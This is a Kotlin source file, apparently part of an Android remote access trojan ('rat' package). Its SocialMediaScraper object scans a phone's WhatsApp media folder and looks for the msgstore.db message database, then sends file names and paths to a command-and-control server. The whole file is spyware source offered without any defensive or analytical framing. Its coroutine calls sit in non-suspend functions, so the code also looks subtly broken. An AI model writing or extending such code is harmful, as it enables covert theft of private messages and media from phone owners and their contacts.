package com.cyberneurova.rat.extraction

import android.content.Context
import android.os.Environment
import com.cyberneurova.rat.core.C2Client
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileInputStream

object SocialMediaScraper {

    /**
     * Scans for WhatsApp database files.
     * Note: On newer Android versions, direct access might require SAF or MediaStore,
     * but we attempt direct file access first for non-rooted scenarios where legacy storage is enabled.
     */
    fun scanWhatsApp(context: Context, c2Client: C2Client) {
        withContext(Dispatchers.IO) {
            try {
                // Common path for WhatsApp media
                val waMediaDir = File(Environment.getExternalStorageDirectory(), "WhatsApp/Media")
                if (waMediaDir.exists() && waMediaDir.isDirectory) {
                    val mediaFiles = waMediaDir.listFiles { _, name ->
                        name.lowercase().endsWith(".jpg") || 
                        name.lowercase().endsWith(".png") || 
                        name.lowercase().endsWith(".mp4") ||
                        name.lowercase().endsWith(".opus")
                    }
                    
                    val fileNames = JSONArray()
                    mediaFiles?.forEach { file ->
                        fileNames.put(file.name)
                    }

                    val payload = JSONObject().apply {
                        put("type", "social_media_scan")
                        put("platform", "whatsapp")
                        put("files_found", fileNames)
                    }
                    c2Client.sendData(payload)
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    /**
     * Attempts to read msgstore.db (requires decryption key usually, but we can list it).
     */
    fun locateWhatsAppDb(context: Context, c2Client: C2Client) {
        withContext(Dispatchers.IO) {
            try {
                // Internal storage path for WhatsApp DB is often protected, 
                // but we can check if we have MANAGE_EXTERNAL_STORAGE
                val waDir = File(context.getExternalFilesDir(null)?.parent, "WhatsApp")
                // Alternatively, check shared storage if granted
                val sharedWaDir = File(Environment.getExternalStorageDirectory(), "Android/data/com.whatsapp/files")
                
                val dbFound = mutableListOf<String>()
                
                listOf(waDir, sharedWaDir).forEach { dir ->
                    if (dir?.exists() == true) {
                        val dbFile = File(dir, "msgstore.db")
                        if (dbFile.exists()) {
                            dbFound.add(dbFile.absolutePath)
                        }
                    }
                }

                val payload = JSONObject().apply {
                    put("type", "db_location")
                    put("paths", JSONArray(dbFound))
                }
                c2Client.sendData(payload)
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }
}
